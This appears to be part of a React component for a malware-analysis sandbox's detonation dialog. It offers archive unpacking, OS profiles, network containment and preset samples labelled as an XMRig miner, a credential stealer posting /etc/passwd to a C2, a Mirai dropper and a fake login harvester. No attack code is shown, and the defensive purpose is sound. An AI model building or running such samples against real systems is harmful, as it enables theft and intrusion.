              </div>

              {/* ELF Architecture Triage Banner */}
              {isTriagingElf && (
                <div className="p-2.5 rounded-xl bg-cyan-950/30 border border-cyan-500/30 text-xs font-mono flex items-center gap-2 text-cyan-300">
                  <RefreshCw className="h-3.5 w-3.5 animate-spin text-cyan-400" />
                  <span>Inspecting ELF header &amp; architecture triage...</span>
                </div>
              )}

              {elfTriage?.is_elf && (
                <div className="p-3 rounded-xl bg-gradient-to-r from-cyan-950/50 via-slate-900 to-indigo-950/40 border border-cyan-500/40 text-xs font-mono flex items-center justify-between shadow-lg shadow-cyan-950/20">
                  <div className="flex items-center gap-2.5">
                    <div className="p-1.5 rounded-lg bg-cyan-500/20 text-cyan-400 border border-cyan-500/30">
                      <Cpu className="h-4 w-4" />
                    </div>
                    <div>
                      <div className="text-cyan-200 font-bold flex items-center gap-2">
                        <span>ELF Triage:</span>
                        <span className="text-white uppercase font-black px-1.5 py-0.5 rounded bg-cyan-500/20 text-[10px] border border-cyan-400/30">
                          {elfTriage.arch?.toUpperCase()}
                        </span>
                        <span className="text-slate-300 text-[11px]">
                          ({elfTriage.bitness}-bit, {elfTriage.endianness === 'big' ? 'Big-Endian MSB' : 'Little-Endian LSB'})
                        </span>
                      </div>
                      <div className="text-[10px] text-slate-400 font-sans mt-0.5">
                        Selected profile: <strong className="text-cyan-300">{elfTriage.recommended_profile}</strong> • {elfTriage.description}
                      </div>
                    </div>
                  </div>
                  <span className="text-[10px] font-mono px-2 py-1 rounded bg-emerald-500/15 text-emerald-400 border border-emerald-500/30 font-semibold shrink-0">
                    Auto-Matched
                  </span>
                </div>
              )}

              {/* Archive Pre-Flight Inspection & Payload Picker */}
              {isInspectingArchive && (
                <div className="p-2.5 rounded-xl bg-amber-950/30 border border-amber-500/30 text-xs font-mono flex items-center gap-2 text-amber-300">
                  <RefreshCw className="h-3.5 w-3.5 animate-spin text-amber-400" />
                  <span>Inspecting archive contents &amp; validating password...</span>
                </div>
              )}

              {archiveInspection?.is_archive && (
                <div className="p-3.5 rounded-xl bg-gradient-to-b from-amber-950/20 via-slate-900 to-slate-950 border border-amber-500/40 text-xs font-mono shadow-xl space-y-2.5">
                  <div className="flex items-center justify-between">
                    <div className="flex items-center gap-2">
                      <div className="p-1.5 rounded-lg bg-amber-500/20 text-amber-400 border border-amber-500/30">
                        <Archive className="h-4 w-4" />
                      </div>
                      <div>
                        <div className="text-amber-200 font-bold flex items-center gap-1.5">
                          <span>Archive Payload Picker</span>
                          <span className="text-[10px] uppercase px-1.5 py-0.5 rounded bg-amber-500/20 text-amber-300 border border-amber-500/40 font-black">
                            {archiveInspection.archive_type.toUpperCase()}
                          </span>
                        </div>
                        <div className="text-[10px] text-slate-400 font-sans">
                          {archiveInspection.entries.length} items found • Select target executable for micro-VM detonation
                        </div>
                      </div>
                    </div>

                    <div className="flex items-center gap-1.5">
                      {archiveInspection.is_encrypted ? (
                        <span
                          className={`text-[10px] font-mono px-2 py-0.5 rounded border flex items-center gap-1 font-semibold ${
                            archiveInspection.password_valid
                              ? 'bg-emerald-500/15 text-emerald-400 border-emerald-500/30'
                              : 'bg-rose-500/15 text-rose-400 border-rose-500/30'
                          }`}
                        >
                          <Lock className="h-3 w-3" />
                          <span>{archiveInspection.password_valid ? 'Unlocked' : 'Password Protected'}</span>
                        </span>
                      ) : (
                        <span className="text-[10px] font-mono px-2 py-0.5 rounded bg-slate-800 text-slate-300 border border-slate-700 flex items-center gap-1">
                          <Unlock className="h-3 w-3 text-slate-400" />
                          <span>Unencrypted</span>
                        </span>
                      )}
                    </div>
                  </div>

                  {/* Password Input & Rescan Bar */}
                  {archiveInspection.is_encrypted && (
                    <div className="pt-1">
                      <label className="block text-[10px] font-mono text-slate-400 uppercase font-bold mb-1">
                        Archive Decryption Password (Default: infected)
                      </label>
                      <div className="flex items-center gap-2">
                        <div className="relative flex-1">
                          <div className="absolute inset-y-0 left-0 pl-2.5 flex items-center pointer-events-none text-slate-500">
                            <Key className="h-3.5 w-3.5" />
                          </div>
                          <input
                            type="text"
                            value={archivePassword}
                            onChange={(e) => setArchivePassword(e.target.value)}
                            onKeyDown={(e) => {
                              if (e.key === 'Enter' && selectedFile) {
                                e.preventDefault();
                                inspectArchiveFile(selectedFile, archivePassword);
                              }
                            }}
                            placeholder="Password (e.g. infected, malware, 1234)"
                            className="w-full bg-slate-950 border border-slate-700/80 rounded-lg pl-8 pr-3 py-1.5 text-xs font-mono text-slate-100 placeholder-slate-500 focus:outline-none focus:border-amber-400"
                          />
                        </div>
                        <button
                          type="button"
                          disabled={isInspectingArchive || !selectedFile}
                          onClick={() => selectedFile && inspectArchiveFile(selectedFile, archivePassword)}
                          className="px-3 py-1.5 rounded-lg bg-amber-600 hover:bg-amber-500 active:bg-amber-700 text-white text-xs font-mono font-bold flex items-center gap-1.5 shadow-sm shadow-amber-900/30 cursor-pointer disabled:opacity-50"
                        >
                          {isInspectingArchive ? (
                            <RefreshCw className="h-3.5 w-3.5 animate-spin" />
                          ) : (
                            <RefreshCw className="h-3.5 w-3.5" />
                          )}
                          <span>Unlock / Rescan</span>
                        </button>
                      </div>

                      {!archiveInspection.password_valid && (
                        <div className="mt-2 p-2 rounded-lg bg-rose-950/40 border border-rose-500/40 text-[11px] font-mono text-rose-300 flex items-center gap-1.5">
                          <AlertCircle className="h-3.5 w-3.5 text-rose-400 shrink-0" />
                          <span>
                            {archiveInspection.error || 'Password invalid. Please verify archive password.'}
                          </span>
                        </div>
                      )}
                    </div>
                  )}

                  {/* Interactive File Selector Table */}
                  {archiveInspection.entries.length > 0 ? (
                    <div className="border border-slate-800 rounded-lg overflow-hidden bg-slate-950/80">
                      <div className="px-3 py-1.5 bg-slate-900/90 border-b border-slate-800 text-[10px] font-mono uppercase text-slate-400 flex items-center justify-between">
                        <span>Select Executable to Detonate</span>
                        <span className="text-cyan-400 font-bold truncate max-w-[200px]">
                          {selectedArchiveEntry || 'None selected'}
                        </span>
                      </div>
                      <div className="max-h-36 overflow-y-auto divide-y divide-slate-800/60 font-mono text-xs">
                        {archiveInspection.entries.map((entry) => {
                          const isSelected = selectedArchiveEntry === entry.filename;
                          const isRecommended =
                            entry.is_recommended ||
                            archiveInspection.recommended_entry === entry.filename;
                          return (
                            <div
                              key={entry.filename}
                              onClick={() => {
                                if (!entry.is_directory) {
                                  setSelectedArchiveEntry(entry.filename);
                                  setOsProfile(detectOs(entry.filename));
                                }
                              }}
                              className={`px-3 py-2 flex items-center justify-between transition-colors ${
                                entry.is_directory
                                  ? 'opacity-40 cursor-not-allowed bg-slate-950/40'
                                  : isSelected
                                  ? 'bg-cyan-950/40 border-l-2 border-cyan-400 cursor-pointer text-cyan-200'
                                  : 'hover:bg-slate-900/60 cursor-pointer text-slate-300'
                              }`}
                            >
                              <div className="flex items-center gap-2 min-w-0">
                                <input
                                  type="radio"
                                  name="archive_selected_payload"
                                  checked={isSelected}
                                  disabled={entry.is_directory}
                                  onChange={() => {
                                    setSelectedArchiveEntry(entry.filename);
                                    setOsProfile(detectOs(entry.filename));
                                  }}
                                  className="text-cyan-500 focus:ring-0"
                                />
                                <span className="truncate">{entry.filename}</span>
                                {isRecommended && (
                                  <span className="px-1.5 py-0.5 rounded bg-emerald-500/20 text-emerald-300 border border-emerald-500/40 text-[9px] font-bold shrink-0">
                                    RECOMMENDED
                                  </span>
                                )}
                                {entry.is_executable && !isRecommended && (
                                  <span className="px-1.5 py-0.5 rounded bg-cyan-500/20 text-cyan-300 border border-cyan-500/40 text-[9px] font-semibold shrink-0">
                                    EXEC
                                  </span>
                                )}
                              </div>
                              <div className="text-[11px] text-slate-500 shrink-0 ml-3">
                                {(entry.size_bytes / 1024).toFixed(1)} KB
                              </div>
                            </div>
                          );
                        })}
                      </div>
                    </div>
                  ) : (
                    archiveInspection.is_encrypted &&
                    !archiveInspection.password_valid && (
                      <div className="p-3 text-center text-xs text-slate-400 font-sans">
                        Encrypted payload headers locked. Enter archive password above and click "Unlock / Rescan" to view executable files.
                      </div>
                    )
                  )}
                </div>
              )}

              {/* Quick Showcase Samples */}
              <div>
                <div className="flex items-center gap-1.5 text-[10px] font-mono text-slate-400 uppercase font-bold mb-1.5">
                  <Sparkles className="h-3 w-3 text-cyan-400" />
                  <span>1-Click Test Samples</span>
                </div>
                <div className="grid grid-cols-2 sm:grid-cols-4 gap-2">
                  <button
                    type="button"
                    onClick={() => selectShowcase('miner')}
                    className={`p-2 rounded-xl border text-left transition-all ${
                      selectedFile?.name === 'crypto_miner_sim.sh'
                        ? 'bg-amber-950/60 border-amber-500 shadow-sm'
                        : 'bg-slate-950/60 border-slate-800/80 hover:border-slate-700 hover:bg-slate-900/60'
                    }`}
                  >
                    <div className="flex items-center gap-1 text-amber-400 mb-0.5">
                      <Cpu className="h-3 w-3" />
                      <span className="font-bold font-mono text-xs text-slate-200">XMRig Miner</span>
                    </div>
                    <div className="text-[10px] text-slate-400 font-sans leading-tight">
                      Mining loop &amp; stratum pool
                    </div>
                  </button>

                  <button
                    type="button"
                    onClick={() => selectShowcase('stealer')}
                    className={`p-2 rounded-xl border text-left transition-all ${
                      selectedFile?.name === 'credential_stealer.sh'
                        ? 'bg-cyan-950/60 border-cyan-500 shadow-sm'
                        : 'bg-slate-950/60 border-slate-800/80 hover:border-slate-700 hover:bg-slate-900/60'
                    }`}
                  >
                    <div className="flex items-center gap-1 text-cyan-400 mb-0.5">
                      <Globe className="h-3 w-3" />
                      <span className="font-bold font-mono text-xs text-slate-200">C2 Exfil</span>
                    </div>
                    <div className="text-[10px] text-slate-400 font-sans leading-tight">
                      /etc/passwd C2 POST gate
                    </div>
                  </button>

                  <button
                    type="button"
                    onClick={() => selectShowcase('mirai')}
                    className={`p-2 rounded-xl border text-left transition-all ${
                      selectedFile?.name === 'mirai_mips_botnet.elf'
                        ? 'bg-purple-950/60 border-purple-500 shadow-sm'
                        : 'bg-slate-950/60 border-slate-800/80 hover:border-slate-700 hover:bg-slate-900/60'
                    }`}
                  >
                    <div className="flex items-center gap-1 text-purple-400 mb-0.5">
                      <Cpu className="h-3 w-3" />
                      <span className="font-bold font-mono text-xs text-slate-200">Mirai MIPS</span>
                    </div>
                    <div className="text-[10px] text-slate-400 font-sans leading-tight">
                      MIPS router botnet dropper
                    </div>
                  </button>

                  <button
                    type="button"
                    onClick={() => selectShowcase('eicar')}
                    className={`p-2 rounded-xl border text-left transition-all ${
                      selectedFile?.name === 'eicar.com'
                        ? 'bg-red-950/60 border-red-500 shadow-sm'
                        : 'bg-slate-950/60 border-slate-800/80 hover:border-slate-700 hover:bg-slate-900/60'
                    }`}
                  >
                    <div className="flex items-center gap-1 text-red-400 mb-0.5">
                      <ShieldAlert className="h-3 w-3" />
                      <span className="font-bold font-mono text-xs text-slate-200">EICAR Test</span>
                    </div>
                    <div className="text-[10px] text-slate-400 font-sans leading-tight">
                      Standard AV test signature
                    </div>
                  </button>
                </div>
              </div>
            </>
          ) : detonationMode === 'url' ? (
            <div className="space-y-3">
              {/* Target URL Input */}
              <div>
                <label className="block text-[10px] font-mono text-slate-400 uppercase font-bold mb-1.5">
                  Target Suspicious URL
                </label>
                <div className="relative">
                  <div className="absolute inset-y-0 left-0 pl-3 flex items-center pointer-events-none text-cyan-400">
                    <Globe className="h-4 w-4" />
                  </div>
                  <input
                    type="url"
                    value={targetUrl}
                    onChange={(e) => {
                      setTargetUrl(e.target.value);
                      setErrorMessage(null);
                    }}
                    placeholder="http://192.168.100.2:8080/login.php"
                    className="w-full bg-slate-950 border border-slate-700/80 rounded-xl pl-9 pr-3 py-2 text-xs font-mono text-slate-100 placeholder-slate-500 focus:outline-none focus:border-cyan-500 focus:ring-1 focus:ring-cyan-500/50"
                  />
                </div>
              </div>

              {/* 1-Click Phishing & Web Samples */}
              <div>
                <div className="flex items-center gap-1.5 text-[10px] font-mono text-slate-400 uppercase font-bold mb-1.5">
                  <Sparkles className="h-3 w-3 text-cyan-400" />
                  <span>Preset Web Threat &amp; Phishing Links</span>
                </div>
                <div className="grid grid-cols-2 gap-2">
                  <button
                    type="button"
                    onClick={() => {
                      setTargetUrl('http://192.168.100.2:8080/login.php');
                      setOsProfile('linux_alpine');
                      setErrorMessage(null);
                    }}
                    className={`p-2 rounded-xl border text-left transition-all ${
                      targetUrl === 'http://192.168.100.2:8080/login.php'
                        ? 'bg-cyan-950/60 border-cyan-500 shadow-sm'
                        : 'bg-slate-950/60 border-slate-800/80 hover:border-slate-700 hover:bg-slate-900/60'
                    }`}
                  >
                    <div className="flex items-center gap-1 text-cyan-400 mb-0.5">
                      <ShieldAlert className="h-3 w-3" />
                      <span className="font-bold font-mono text-xs text-slate-200">Fake Login Portal</span>
                    </div>
                    <div className="text-[10px] text-slate-400 font-sans leading-tight">
                      Credential harvester with &lt;input type="password"&gt;
                    </div>
                  </button>

                  <button
                    type="button"
                    onClick={() => {
                      setTargetUrl('http://192.168.100.2:8080/gate.php');
                      setOsProfile('linux_alpine');
                      setErrorMessage(null);
                    }}
                    className={`p-2 rounded-xl border text-left transition-all ${
                      targetUrl === 'http://192.168.100.2:8080/gate.php'
                        ? 'bg-indigo-950/60 border-indigo-500 shadow-sm'
                        : 'bg-slate-950/60 border-slate-800/80 hover:border-slate-700 hover:bg-slate-900/60'
                    }`}
                  >
                    <div className="flex items-center gap-1 text-indigo-400 mb-0.5">
                      <Globe className="h-3 w-3" />
                      <span className="font-bold font-mono text-xs text-slate-200">C2 Redirector Gate</span>
                    </div>
                    <div className="text-[10px] text-slate-400 font-sans leading-tight">
                      Multi-hop HTTP 302 redirection to secondary server
                    </div>
                  </button>
                </div>
              </div>

              {/* Client Mode Selector */}
              <div>
                <label className="block text-[10px] font-mono text-slate-400 uppercase font-bold mb-1.5">
                  Automated Client Mode
                </label>
                <div className="grid grid-cols-2 gap-2">
                  <button
                    type="button"
                    onClick={() => setClientMode('headless_curl')}
                    className={`p-2 rounded-xl border text-left transition-all ${
                      clientMode === 'headless_curl'
                        ? 'bg-cyan-950/60 border-cyan-500 shadow-sm'
                        : 'bg-slate-950/60 border-slate-800/80 hover:border-slate-700'
                    }`}
                  >
                    <div className="flex items-center gap-1 text-cyan-400 mb-0.5">
                      <Terminal className="h-3 w-3" />
                      <span className="font-mono text-xs font-bold text-slate-200">Headless cURL</span>
                    </div>
                    <div className="text-[10px] text-slate-400 font-sans leading-tight">
                      Header tracing, redirection inspection
                    </div>
                  </button>

                  <button
                    type="button"
                    onClick={() => setClientMode('browser')}
                    className={`p-2 rounded-xl border text-left transition-all ${
                      clientMode === 'browser'
                        ? 'bg-indigo-950/60 border-indigo-500 shadow-sm'
                        : 'bg-slate-950/60 border-slate-800/80 hover:border-slate-700'
                    }`}
                  >
                    <div className="flex items-center gap-1 text-indigo-400 mb-0.5">
                      <Globe className="h-3 w-3" />
                      <span className="font-mono text-xs font-bold text-slate-200">Desktop Browser</span>
                    </div>
                    <div className="text-[10px] text-slate-400 font-sans leading-tight">
                      Full graphical browser session inside guest VM
                    </div>
                  </button>
                </div>
              </div>
            </div>
          ) : (
            <div className="p-4 rounded-xl bg-emerald-950/20 border border-emerald-500/30 space-y-2.5 animate-in fade-in duration-150">
              <div className="flex items-center gap-2 text-emerald-300 font-mono text-xs font-bold">
                <Terminal className="h-4 w-4 shrink-0" />
                <span>Interactive Clean-Room MicroVM Boot</span>
                <span className="px-2 py-0.5 rounded-full bg-emerald-500/15 border border-emerald-500/30 text-[10px]">
                  Zero Sample Required
                </span>
              </div>
              <p className="text-xs text-slate-300 leading-relaxed">
                Boot an isolated copy-on-write guest VM directly into interactive noVNC / VirtIO terminal without staging malware up front.
                Explore the clean OS baseline, plant honeyfiles or registry decoys, save a CoW snapshot checkpoint, and use <strong className="text-cyan-300">📤 Drop Sample</strong> inside the Cockpit whenever ready to drop and detonate a payload mid-session.
              </p>
            </div>
          )}

          {/* Target Environment Selector with OS Availability Badges */}
          <div>
            <div className="flex flex-wrap items-center justify-between gap-3 text-[10px] font-mono text-slate-400 uppercase font-bold mb-2.5">
              <span className="flex items-center gap-1.5 shrink-0">
                <Terminal className="h-3 w-3 text-cyan-400" />
                <span>Target Guest Environment</span>
              </span>
              <span className="text-[10px] text-slate-500 font-normal lowercase shrink-0">
                disk presence verified via host API
              </span>
            </div>

            <div className="grid grid-cols-2 gap-2">
              {profiles.map((prof) => {
                const isSelected = osProfile === prof.id;
                const isAlpine = prof.id === 'linux_alpine';
                const isUbuntu = prof.id === 'linux_ubuntu';
                const isWin = prof.id.startsWith('windows');
                const isMips = prof.id.includes('mips');
                const isArm = prof.id.includes('arm');

                return (
                  <button
                    key={prof.id}
                    id={`btn-profile-${prof.id}`}
                    type="button"
                    onClick={() => {
                      setOsProfile(prof.id);
                      setErrorMessage(null);
                    }}
                    className={`p-2.5 rounded-xl border text-left transition-all relative group cursor-pointer ${
                      isSelected
                        ? prof.installed
                          ? 'bg-cyan-950/50 border-cyan-500 shadow-md shadow-cyan-500/25 ring-2 ring-cyan-500/80 shadow-[0_0_12px_rgba(6,182,212,0.25)]'
                          : 'bg-amber-950/40 border-amber-500/80 shadow-md shadow-amber-500/25 ring-2 ring-amber-500/80'
                        : 'bg-slate-950/50 border-slate-800/80 hover:border-slate-700 hover:bg-slate-900/50'
                    }`}
                  >
                    <div className="flex items-center justify-between mb-1">
                      <span className="font-bold font-mono text-xs text-slate-100 flex items-center gap-1.5">
                        <span>{isWin ? '🪟' : isUbuntu ? '🟠' : isMips ? '📡' : isArm ? '📱' : '🏔️'}</span>
                        <span className="truncate">{prof.name.split('(')[0].trim()}</span>
                      </span>

                      {/* Ready vs Setup Required Badge */}
                      {prof.installed ? (
                        <span className="flex items-center gap-1 text-[9px] font-mono px-1.5 py-0.2 rounded bg-emerald-500/15 text-emerald-400 border border-emerald-500/30 font-semibold shrink-0">
                          <span className="w-1.5 h-1.5 rounded-full bg-emerald-400 animate-pulse" />
                          Ready
                        </span>
                      ) : (
                        <span className="flex items-center gap-1 text-[9px] font-mono px-1.5 py-0.2 rounded bg-amber-500/15 text-amber-400 border border-amber-500/30 font-semibold shrink-0">
                          <span className="w-1.5 h-1.5 rounded-full bg-amber-400" />
                          Needs Setup
                        </span>
                      )}
                    </div>

                    <div className="flex items-center justify-between text-[10px] text-slate-400 font-sans mt-0.5">
                      <span className="truncate">{prof.description.split('.')[0]}</span>
                      <span className="font-mono text-[9px] text-slate-500 shrink-0 ml-1">
                        {prof.installed ? `${prof.size_mb} MB` : 'No Image'}
                      </span>
                    </div>
                  </button>
                );
              })}
            </div>
          </div>

          {/* Format Incompatibility Warning Banner */}
          {detonationMode === 'file' && getFormatCompatibilityWarning() && (
            <div className="p-3 rounded-xl bg-amber-950/40 border border-amber-500/60 text-amber-200 text-xs font-mono flex items-center gap-2.5 animate-in fade-in">
              <AlertTriangle className="h-4 w-4 text-amber-400 shrink-0" />
              <span>{getFormatCompatibilityWarning()}</span>
            </div>
          )}

          {/* Uninstalled Profile Terminal Callout & Setup Guide */}
          {!isProfileInstalled && currentProfile && (
            <div className="p-3 rounded-xl bg-amber-950/30 border border-amber-500/30 text-amber-200 text-xs font-mono flex flex-col gap-2 animate-in fade-in">
              <div className="flex items-center gap-2 font-bold text-amber-400">
                <AlertTriangle className="h-4 w-4 shrink-0" />
                <span>Base Image Missing: {currentProfile.name}</span>
              </div>
              <p className="text-[11px] text-slate-300 font-sans leading-relaxed">
                The QEMU/KVM backing disk image is not found at <code className="text-amber-300">{currentProfile.path}</code>. Run this setup script in your terminal to provision it automatically:
              </p>
              <div className="flex items-center justify-between px-3 py-1.5 rounded-lg bg-black/70 border border-amber-500/30 text-emerald-400 font-mono text-[11px]">
                <span className="truncate select-all">{currentProfile.setup_cmd}</span>
                <button
                  type="button"
                  onClick={() => copySetupCmd(currentProfile.setup_cmd)}
                  className="flex items-center gap-1 ml-2 text-slate-400 hover:text-white transition-colors shrink-0 text-[10px] uppercase font-bold"
                  title="Copy command to clipboard"
                >
                  {copiedCmd ? (
                    <>
                      <Check className="h-3 w-3 text-emerald-400" />
                      <span className="text-emerald-400">Copied</span>
                    </>
                  ) : (
                    <>
                      <Copy className="h-3 w-3" />
                      <span>Copy</span>
                    </>
                  )}
                </button>
              </div>
            </div>
          )}

          {/* Configuration Grid */}
          <div className="grid grid-cols-1 md:grid-cols-3 gap-3 pt-1">
            <div>
              <label className="block text-[10px] font-mono text-slate-400 uppercase font-bold mb-1">Countdown Timeout</label>
              <select
                id="select-timeout-sec"
                value={isManualStop ? 0 : timeoutSec}
                onChange={(e) => {
                  const val = Number(e.target.value);
                  if (val === 0) {
                    setIsManualStop(true);
                    setTimeoutSec(0);
                  } else {
                    setIsManualStop(false);
                    setTimeoutSec(val);
                  }
                }}
                className="w-full bg-slate-950 border border-slate-700/80 rounded-lg px-3 py-1.5 text-xs font-mono text-slate-200 focus:outline-none focus:border-cyan-500"
              >
                <option value={60}>60 Seconds (Express Triage)</option>
                <option value={120}>120 Seconds (Fast Sandbox)</option>
                <option value={300}>300 Seconds (Standard Analysis - Default)</option>
                <option value={600}>600 Seconds (Deep Persistence Audit - 10 Min)</option>
                <option value={900}>900 Seconds (Extended Triage - 15 Min)</option>
                <option value={0}>Manual Stop (∞ Infinite - Run Until Killed)</option>
              </select>

              <label className="flex items-center gap-2 mt-2 cursor-pointer select-none">
                <input
                  id="checkbox-manual-stop"
                  type="checkbox"
                  checked={isManualStop}
                  onChange={(e) => {
                    const checked = e.target.checked;
                    setIsManualStop(checked);
                    if (checked) {
                      setTimeoutSec(0);
                    } else {
                      setTimeoutSec(300);
                    }
                  }}
                  className="rounded border-slate-700 bg-slate-950 text-cyan-500 focus:ring-0 focus:ring-offset-0 h-3.5 w-3.5 accent-cyan-500 cursor-pointer"
                />
                <span className="text-[10px] font-mono text-slate-300 leading-tight">
                  Keep VM alive until manually killed
                </span>
              </label>
            </div>

            <div>
              <label className="block text-[10px] font-mono text-slate-400 uppercase font-bold mb-1">RAM Allocation</label>
              <select
                id="select-ram-mb"
                value={ramMb}
                onChange={(e) => setRamMb(Number(e.target.value))}
                className="w-full bg-slate-950 border border-slate-700/80 rounded-lg px-3 py-1.5 text-xs font-mono text-slate-200 focus:outline-none focus:border-cyan-500"
              >
                <option value={512}>512 MB (Alpine / Micro-VM)</option>
                <option value={1024}>1024 MB (Ubuntu / Standard)</option>
                <option value={2048}>2048 MB (Windows Minimum)</option>
                <option value={4096}>4096 MB (High Performance)</option>
                <option value={8192}>8192 MB (Heavy Sandbox)</option>
              </select>
              <span className="block text-[10px] font-mono text-cyan-400/80 mt-2 leading-tight">
                ⚡ Auto-tuned for {osProfile.replace('_', ' ')}
              </span>
            </div>

            <div>
              <label className="block text-[10px] font-mono text-slate-400 uppercase font-bold mb-1">Network Containment</label>
              <div className="flex items-center gap-2 h-[34px]">
                <button
                  type="button"
                  onClick={() => setEnableNetwork(!enableNetwork)}
                  className={`flex-1 flex items-center justify-center gap-2 h-full rounded-lg border font-mono text-xs transition-colors ${
                    enableNetwork
                      ? 'bg-emerald-500/10 border-emerald-500/40 text-emerald-400'
                      : 'bg-red-500/10 border-red-500/40 text-red-400'
                  }`}
                >
                  {enableNetwork ? (
                    <>
                      <Globe className="h-3.5 w-3.5" />
                      <span>FakeNet &amp; Suricata Active</span>
                    </>
                  ) : (
                    <>
                      <ShieldAlert className="h-3.5 w-3.5" />
                      <span>Strict Air-Gap (Offline)</span>
                    </>
                  )}
                </button>
              </div>
              {detonationMode !== 'url' && (
                <label className="flex items-center gap-2 mt-2 cursor-pointer select-none" title="Omit ptrace/strace so TracerPid stays 0 while kernel Netlink + fanotify record telemetry">
                  <input
                    id="checkbox-tracerless-mode"
                    type="checkbox"
                    checked={traceMode === 'tracerless'}
                    onChange={(e) => setTraceMode(e.target.checked ? 'tracerless' : 'strace')}
                    className="rounded border-slate-700 bg-slate-950 text-cyan-500 focus:ring-0 focus:ring-offset-0 h-3.5 w-3.5 accent-cyan-500 cursor-pointer"
                  />
                  <span className="text-[10px] font-mono text-slate-300 leading-tight">
                    Tracerless Mode (Anti-Debug / <span className="text-cyan-400">TracerPid=0</span>)
                  </span>
                </label>
              )}
            </div>
          </div>

          {/* Error Message */}
          {errorMessage && (
            <div className="p-3 rounded-lg bg-red-950/40 border border-red-500/40 text-red-400 text-xs flex items-center gap-2 font-mono">
              <AlertCircle className="h-4 w-4 shrink-0" />
              <span>{errorMessage}</span>
            </div>
          )}
            </>
          )}
        </div>

        {/* Modal Footer */}
        {!isQueued && (
          <div className="flex items-center justify-between px-6 py-3.5 border-t border-slate-800/80 bg-slate-950/70">
            <div className="text-[11px] font-mono text-slate-500">
              {!isProfileInstalled ? (
                <span className="text-amber-400 flex items-center gap-1.5">
                  <AlertTriangle className="h-3.5 w-3.5" />
                  Selected OS base image not found on host
                </span>
              ) : (
                <span>Ready to launch on {currentProfile.name.split('(')[0].trim()}</span>
              )}
            </div>

            <div className="flex items-center gap-2">
              <button
                type="button"
                onClick={onClose}
                disabled={isSubmitting}
                className="px-3.5 py-1.5 rounded-lg hover:bg-slate-800 text-slate-400 hover:text-slate-200 text-xs font-mono transition-colors cursor-pointer"
              >
                Cancel
              </button>
              <button
                id="btn-submit-detonation"
                type="button"
                onClick={handleSubmit}
                disabled={isSubmitting || !isFormValid}
                title={!isProfileInstalled ? 'Selected OS base image not found on host. Run setup script.' : undefined}
                className={`flex items-center gap-2 px-5 py-2 rounded-xl font-mono text-xs font-bold transition-all shadow-md ${
                  isSubmitting || !isFormValid
                    ? 'bg-slate-800 text-slate-500 cursor-not-allowed border border-slate-700/50'
                    : 'bg-gradient-to-r from-emerald-600 to-cyan-600 hover:from-emerald-500 hover:to-cyan-500 text-white shadow-[0_0_15px_rgba(6,182,212,0.35)] cursor-pointer active:scale-95'
                }`}
              >
                {isSubmitting ? (
                  <>
                    <RefreshCw className="h-3.5 w-3.5 animate-spin" />
                    <span>Staging &amp; Spawning...</span>
                  </>
                ) : (
                  <>
                    <Play className="h-3.5 w-3.5 fill-current" />
                    <span>
                      {detonationMode === 'clean_vm'
                        ? 'Boot Interactive VM'
                        : detonationMode === 'url'
                        ? 'Launch URL Detonation'
                        : 'Launch Detonation'}
                    </span>
                  </>
                )}
              </button>
            </div>
          </div>
        )}
      </div>
    </div>,
    document.body
  );
};
